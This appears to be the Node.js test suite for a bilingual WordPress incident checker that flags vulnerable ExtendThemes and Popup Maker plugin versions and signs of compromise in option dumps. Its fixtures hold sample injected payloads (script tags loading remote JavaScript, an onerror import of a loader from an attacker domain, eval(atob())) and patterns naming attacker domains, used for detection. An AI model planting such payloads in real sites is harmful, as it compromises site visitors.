'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const P = require('../pregonero.js');

const fx = (n) => fs.readFileSync(path.join(__dirname, '..', 'fixtures', n), 'utf8');
const has = (r, k, level) => r.findings.some((f) => f.key === k && (!level || f.level === level));
const keys = (r) => r.findings.map((f) => f.key);

test('version comparison handles four-part fixed versions', () => {
  assert.strictEqual(P.cmpVer('2.9.5', '2.9.5.1'), -1);
  assert.strictEqual(P.cmpVer('2.9.5.1', '2.9.5'), 1);
  assert.strictEqual(P.cmpVer('1.24.0', '1.24'), 0);
  assert.strictEqual(P.cmpVer('1.17.0', '1.17.1'), -1);
  assert.strictEqual(P.cmpVer('v1.0.392', '1.0.392.1'), -1);
});

test('the data matches the published ranges (8 ExtendThemes plugins + Popup Maker)', () => {
  const ext = P.FEED_PLUGINS.filter((p) => p.incident === 'extendthemes');
  assert.strictEqual(ext.length, 8);
  const pm = P.FEED_PLUGINS.find((p) => p.slug === 'popup-maker');
  assert.deepStrictEqual([pm.min, pm.max, pm.fixed], ['1.17.1', '1.24.0', '1.25.0']);
  const closed = P.FEED_PLUGINS.filter((p) => p.closed).map((p) => p.slug).sort();
  assert.deepStrictEqual(closed, ['colibri-page-builder', 'iconvert-promoter', 'kubio', 'materialis-companion', 'mesmerize-companion', 'siteleads']);
});

test('wp plugin list (tab-separated, as written to a file) is read with versions', () => {
  const p = P.parseInput(P.DEMOS.exposed);
  assert.strictEqual(p.plugins.length, 5);
  assert.deepStrictEqual(p.plugins.find((x) => x.slug === 'popup-maker'), { slug: 'popup-maker', name: 'popup-maker', version: '1.21.5', status: 'active', source: 'wp-cli' });
  assert.ok(p.formats.includes('plugins-tsv'));
});

test('Popup Maker inside 1.17.1–1.24.0 is a FIX; 1.25.0 is OK; 1.17.0 is a CHECK', () => {
  assert.ok(has(P.analyze('popup-maker 1.24.0'), 'plugin.affected', 'fix'));
  assert.ok(has(P.analyze('popup-maker 1.17.1'), 'plugin.affected', 'fix'));
  assert.ok(has(P.analyze('popup-maker 1.25.0'), 'plugin.fixed', 'ok'));
  assert.ok(has(P.analyze('popup-maker 1.17.0'), 'plugin.old', 'check'));
  assert.strictEqual(P.analyze('popup-maker 1.24.0').verdict, 'exposed');
});

test('Kubio 2.9.5 is affected and closed: the plan blocks the feed and does not promise an update', () => {
  const r = P.analyze('kubio 2.9.5');
  assert.ok(has(r, 'plugin.affected.closed', 'fix'));
  assert.ok(r.steps.some((s) => s.key === 'step.closed'));
  assert.ok(!r.steps.some((s) => (s.cmds || []).some((c) => /plugin update kubio/.test(c))));
  assert.deepStrictEqual(r.blockHosts, ['kubiobuilder.com']);
  assert.match(r.muPlugin, /add_filter\( 'pre_http_request'/);
  assert.match(r.muPlugin, /'kubiobuilder\.com'/);
});

test('Kubio 2.9.5.1 has the fix but stays closed: CHECK, still offers the blocker', () => {
  const r = P.analyze('kubio 2.9.5.1');
  assert.ok(has(r, 'plugin.fixed.closed', 'check'));
  assert.strictEqual(r.verdict, 'check');
  assert.ok(r.muPlugin);
});

test('an open ExtendThemes plugin (One Page Express Companion) gets an update command, no blocker needed beyond its host', () => {
  const r = P.analyze('one-page-express-companion 1.6.55');
  assert.ok(has(r, 'plugin.affected', 'fix'));
  const cmds = r.steps.flatMap((s) => s.cmds || []);
  assert.ok(cmds.includes('wp --skip-plugins --skip-themes plugin update one-page-express-companion --version=1.6.55.1'));
});

test('every command runs without loading plugins or themes', () => {
  const r = P.analyze(P.DEMOS.compromised);
  const cmds = r.steps.flatMap((s) => s.cmds || []).filter((c) => /^wp /.test(c));
  assert.ok(cmds.length >= 4);
  for (const c of cmds) assert.match(c, /^wp --skip-plugins --skip-themes /, c);
});

test('Site Health "Copy site info" is read by plugin name', () => {
  const p = P.parseInput(fx('site-health.txt'));
  const pm = p.plugins.find((x) => x.slug === 'popup-maker');
  assert.ok(pm, 'popup-maker mapped from its display name');
  assert.strictEqual(pm.version, '1.20.5');
  assert.strictEqual(pm.status, 'active');
  const k = p.plugins.find((x) => x.slug === 'kubio');
  assert.strictEqual(k.status, 'inactive');
  const r = P.analyze(p);
  assert.ok(has(r, 'plugin.affected', 'fix'));
  assert.ok(has(r, 'plugin.affected.closed', 'fix'));
});

test('a phpMyAdmin SQL export with a custom prefix and escaped quotes is parsed', () => {
  const o = P.parseSqlOptions(P.DEMOS.sql);
  assert.strictEqual(o.length, 4);
  const t = o.find((x) => x.name === '_transient_pum_plugin_notices');
  assert.match(t.value, /<script src=\\?"https:\/\/static\.example\.org\/n\.js/);
  assert.strictEqual(t.autoload, 'off');
});

test('SQL with doubled single quotes and multiple INSERT statements', () => {
  const sql = "INSERT INTO `wp_options` VALUES (1,'blogname','Bob''s Bakery','yes');\nINSERT INTO `wp_options` VALUES (2,'_wp_0a1b2c_hd','x','no'),(3,'admin_email','a@example.com','yes');";
  const o = P.parseSqlOptions(sql);
  assert.deepStrictEqual(o.map((x) => x.name), ['blogname', '_wp_0a1b2c_hd', 'admin_email']);
  assert.strictEqual(o[0].value, "Bob's Bakery");
});

test('a cached Popup Maker notice with a script is a FIX and makes the verdict "compromised"', () => {
  const r = P.analyze(P.DEMOS.sql);
  assert.ok(has(r, 'notice.script', 'fix'));
  assert.strictEqual(r.verdict, 'compromised');
  assert.ok(r.transients.includes('pum_plugin_notices'));
  assert.ok(has(r, 'opt.scriptstore', 'info'), 'header snippet plugins are not alarms');
  assert.ok(has(r, 'plugin.activedb', 'check'), 'Popup Maker found in active_plugins without a version');
});

test('the hidden-admin credential option and the xjox option are indicators', () => {
  const r = P.analyze('option_name\toption_value\n_wp_3fa9c1_hd\tsecret\nwp_0a1b2c_hd\tx\nxjox_a1b2c3_cfg\t{}\nblogname\tShop');
  assert.strictEqual(r.findings.filter((f) => f.key === 'trace.hd').length, 2, 'leading underscore optional');
  assert.ok(has(r, 'trace.xjox', 'fix'));
  assert.strictEqual(r.verdict, 'compromised');
  assert.ok(!has(r, 'trace.hd') || !r.findings.some((f) => f.vars.option === 'blogname'));
});

test('published indicator strings are found anywhere in option values (cron, transients)', () => {
  const cron = 'option_name\toption_value\ncron\ta:1:{i:1765000000;a:1:{s:7:"xjox_hb";a:0:{}}}';
  const r = P.analyze(cron);
  assert.ok(has(r, 'opt.ioc', 'fix'));
  assert.strictEqual(r.verdict, 'compromised');
  const d = 'kii' + 'ngxross';
  const r2 = P.analyze('option_name\toption_value\n_transient_mesmerize_notifications\t<img src=x onerror="import(\'https://' + d + '.com/loader.js\')">');
  assert.ok(has(r2, 'opt.ioc', 'fix'));
  assert.ok(r2.transients.includes('mesmerize_notifications'));
});

test('the fake plugin hidden from the list but active in the database is caught, without a duplicate alert', () => {
  const r = P.analyze(P.DEMOS.compromised);
  assert.ok(has(r, 'fake.active', 'fix'));
  assert.ok(!r.findings.some((f) => f.key === 'opt.ioc' && f.vars.option === 'active_plugins'));
  assert.ok(has(r, 'notice.script', 'fix'));
  assert.ok(has(r, 'trace.hd', 'fix'));
  assert.strictEqual(r.verdict, 'compromised');
});

test('a fake plugin in the plugin list is an indicator', () => {
  const r = P.analyze('name,status,version\nwp-uploads-manager,active,1.0.0\nakismet,active,5.5');
  assert.ok(has(r, 'fake.plugin', 'fix'));
  assert.strictEqual(r.verdict, 'compromised');
});

test('a plugin active in the database but missing from the plugin list is flagged', () => {
  const input = 'name\tstatus\tversion\nakismet\tactive\t5.5\n\noption_name\toption_value\nactive_plugins\ta:2:{i:0;s:19:"akismet/akismet.php";i:1;s:20:"sneaky/sneaky-cc.php";}';
  const r = P.analyze(input);
  const f = r.findings.find((x) => x.key === 'plugin.hidden');
  assert.ok(f);
  assert.strictEqual(f.vars.slugs, 'sneaky');
});

test('a script in a notice-like transient from an unknown plugin is a FIX; in another option it is a CHECK', () => {
  const r = P.analyze('option_name\toption_value\n_transient_acme_remote_notices\t<script src="https://x.example.com/a.js"></script>\nacme_settings\t{"html":"<script>eval(atob(\'aGk=\'))</script>"}');
  assert.ok(has(r, 'notice.generic', 'fix'));
  assert.ok(has(r, 'opt.script', 'check'));
  assert.ok(r.transients.includes('acme_remote_notices'));
  assert.strictEqual(r.verdict, 'exposed');
});

test('a clean site: no alarm, exit-ok verdict, no blocker', () => {
  const r = P.analyze(P.DEMOS.clean);
  assert.strictEqual(r.verdict, 'ok');
  assert.strictEqual(r.muPlugin, null);
  assert.ok(has(r, 'notice.cached', 'info'));
  assert.ok(has(r, 'opts.clean', 'ok'));
});

test('CSV option values with commas, quotes and line breaks stay in one row', () => {
  const csv = 'option_name,option_value,autoload\nblogdescription,"Bread, cakes and ""more""\nsince 1990",on\n_transient_pum_plugin_notices,"<p>Hi</p>\n<script>var a=1</script>",off\nname,status,version\npopup-maker,active,1.22.0\n';
  const p = P.parseInput(csv);
  assert.strictEqual(p.options.length, 2);
  assert.strictEqual(p.options[0].value, 'Bread, cakes and "more"\nsince 1990');
  assert.strictEqual(p.plugins.length, 1, 'a plugin CSV after the options CSV is still read');
  const r = P.analyze(p);
  assert.ok(has(r, 'notice.script', 'fix'));
  assert.ok(has(r, 'plugin.affected', 'fix'));
});

test('WP-CLI ASCII table output (terminal) and JSON output', () => {
  const table = '+-------------+--------+-----------+---------+\n| name        | status | update    | version |\n+-------------+--------+-----------+---------+\n| popup-maker | active | available | 1.23.0  |\n+-------------+--------+-----------+---------+';
  assert.ok(has(P.analyze(table), 'plugin.affected', 'fix'));
  const json = JSON.stringify([{ option_name: '_transient_pum_plugin_notices', option_value: '<script src="https://a.example/x.js"></script>' }]);
  assert.ok(has(P.analyze(json), 'notice.script', 'fix'));
  const json2 = JSON.stringify([{ name: 'kubio', status: 'active', version: '2.9.4' }]);
  assert.ok(has(P.analyze(json2), 'plugin.affected.closed', 'fix'));
});

test('wp db query output keeps escaped line breaks inside a value', () => {
  const r = P.parseInput('option_name\toption_value\n_transient_kubio_remote_notifications\t<p>a</p>\\n<script>x()</script>');
  assert.strictEqual(r.options[0].value, '<p>a</p>\n<script>x()</script>');
});

test('empty and unrelated input', () => {
  assert.strictEqual(P.analyze('').verdict, 'empty');
  assert.strictEqual(P.analyze('hello world\nnothing here').verdict, 'empty');
});

test('every finding and step has English and Spanish text', () => {
  const inputs = [P.DEMOS.exposed, P.DEMOS.compromised, P.DEMOS.sql, P.DEMOS.clean, 'kubio 2.9.5.1', 'popup-maker 1.10.0', 'kubio', 'name,status,version\nwp-uploads-manager,active,1\n\noption_name,option_value\nxjox_aaaaaa_cfg,1\nfoo,<script>1</script>\n_transient_x_notice,<script>1</script>'];
  for (const inp of inputs) {
    const r = P.analyze(inp);
    for (const f of r.findings) for (const l of ['en', 'es']) { const t = P.text(f, l); assert.notStrictEqual(t.title, f.key, l + ' ' + f.key); assert.doesNotMatch(t.title + t.why + t.fix, /\{\w+\}/); }
    for (const s of r.steps) for (const l of ['en', 'es']) { assert.ok(P.MSG[l][s.key], l + ' ' + s.key); assert.doesNotMatch(P.stepText(s, l), /\{\w+\}/); }
  }
});

test('this tool file never contains the attackers\' full domain names', () => {
  const src = fs.readFileSync(path.join(__dirname, '..', 'pregonero.js'), 'utf8');
  assert.doesNotMatch(src, new RegExp('kii' + 'ngxross\\.com'));
  assert.doesNotMatch(src, new RegExp('wpopupmaker' + 'r\\.com'));
});

test('command line: exit codes and Spanish output', () => {
  const { spawnSync } = require('child_process');
  const cli = path.join(__dirname, '..', 'pregonero.js');
  const a = spawnSync(process.execPath, [cli, '--demo', 'clean']);
  assert.strictEqual(a.status, 0);
  const b = spawnSync(process.execPath, [cli, '--demo', 'compromised', '--lang', 'es']);
  assert.strictEqual(b.status, 1);
  assert.match(b.stdout.toString(), /trata el sitio como intervenido/);
  const c = spawnSync(process.execPath, [cli, '-'], { input: '' });
  assert.strictEqual(c.status, 2);
  const d = spawnSync(process.execPath, [cli, path.join(__dirname, '..', 'fixtures', 'site-health.txt'), '--json']);
  assert.strictEqual(JSON.parse(d.stdout.toString()).verdict, 'exposed');
});
